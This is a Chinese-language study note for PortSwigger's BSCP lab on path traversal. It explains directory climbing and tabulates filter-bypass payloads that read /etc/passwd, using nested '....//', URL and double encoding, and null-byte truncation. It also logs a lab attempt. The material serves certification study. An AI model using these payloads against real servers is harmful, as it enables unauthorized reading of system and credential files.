# Path Traversal（目錄遍歷）

- **分類**：Server-side（`01-server-side/path-traversal/`）
- **常見 BSCP 階段**：Stage 3（讀取伺服器機密檔案，例如 `/etc/passwd`、考題目標 `/home/carlos/secret`）
- **工具筆記**：[`../../../01-burp-suite/basics.md`](../../../01-burp-suite/basics.md)

---

讀取伺服器上不該給的檔案，常用練習目標為 `/etc/passwd`（Linux）。
成功時 Response 會出現：

```text
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
...
```

---

## 核心觀念：為什麼要三層 `../`

伺服器大概把圖片放在 `/var/www/images/`，程式碼類似 `讀取("/var/www/images/" + filename)`：

- `../` → images 回到 www
- `../../` → 回到 var
- `../../../` → 回到根目錄 `/`，接著 `/etc/passwd` 就到位

> 沒過濾的關卡可以多放幾層，爬到 `/` 之後再 `../` 還是停在 `/`，不會錯。

---

## 繞過技巧對照

| 防禦方式 | Payload | 原理 |
| --- | --- | --- |
| 無過濾 | `../../../etc/passwd` | 直接爬 |
| 過濾 `../`（只刪一次） | `....//....//....//etc/passwd` | 刪掉中間 `../` 後頭尾黏成新的 `../` |
| 過濾 `../`（含反斜線系統） | `....\/....\/....\/etc/passwd` | 同上，用 `\` 配 `/` |
| 絕對路徑可用 | `/etc/passwd` | 不靠 `../`，直接給絕對路徑 |
| URL 解碼後才過濾 | `..%2f..%2f..%2fetc/passwd` | `/` = `%2f`，編碼躲過過濾 |
| 解碼兩次 | `..%252f..%252f..%252fetc/passwd` | `%25` = `%`，解兩次才還原成 `/` |
| 要求路徑開頭正確 | `/var/www/images/../../../etc/passwd` | 開頭符合檢查，後面再爬出去 |
| 要求副檔名 | `../../../etc/passwd%00.png` | null byte 截斷，`.png` 被忽略 |

### `....//` 原理圖解

伺服器把 `../` 刪掉但**只掃一遍**，刪完不再檢查：

```text
....//
  └┬┘      找到中間的 ../ 刪掉
   ↓
../          頭尾黏起來，又變回一個 ../
```

> 一句話：**用「被刪掉後反而組成 `../`」的字串，騙過只檢查一次的過濾器。**

---

## 解題紀錄

### Lab 1 — File path traversal, simple case

- **難度**：Apprentice
- **BSCP 階段關聯**：Stage 3（File Read）
- **漏洞點**：`GET /image?filename=`
- **防禦機制**：無
- **使用工具**：Proxy → HTTP history、Repeater
- **Payload**：
  `../../../etc/passwd`
- **結果**：⏳ 待驗證（lab 實例 `0a5e0006...` 連不上，需重開拿新網址）
- **卡點筆記**：
  - 一開始只放兩層 `../../etc/passwd`，層數不夠（要三層爬到根目錄）。
  - Repeater 出現 **Communication error** 不是層數問題，是**連不到伺服器** —— lab 實例已失效。
  - 區分方式：Response 空白 = 連不到；Response 有 `No such file` = 連得到但路徑錯。
  - 下一步：Access the lab 拿新網址 → 重新 Send to Repeater → 送 `../../../etc/passwd`。

<!-- 之後的關卡照上面格式往下加 -->
